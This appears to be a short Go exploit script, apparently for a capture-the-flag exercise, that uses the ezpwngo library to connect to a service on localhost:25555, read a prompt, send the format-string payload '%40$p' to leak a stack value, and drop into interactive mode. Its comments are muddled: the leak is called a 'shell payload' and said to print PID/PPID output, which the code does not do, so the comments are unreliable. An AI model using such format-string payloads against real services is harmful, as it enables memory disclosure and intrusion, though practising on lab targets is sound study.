package main

import (
	"fmt"
	"log"
	"github.com/yuratwc/ezpwngo"
)

func main() {
	client := ezpwngo.NewPwnClient("localhost:25555", true)
	if err := client.Connect(); err != nil {
		log.Fatal(err)
	}
	defer client.Close()

	// Receive initial prompt from service
	line, _ := client.RecvLineBytes()
	fmt.Printf("Received: %s\n", string(line))

	// Send shell payload
	client.SendLine("%40$p")
	fmt.Println("Sent: PID/PPID output from process")

	// Start interactive mode
	client.StartInteractive()
}
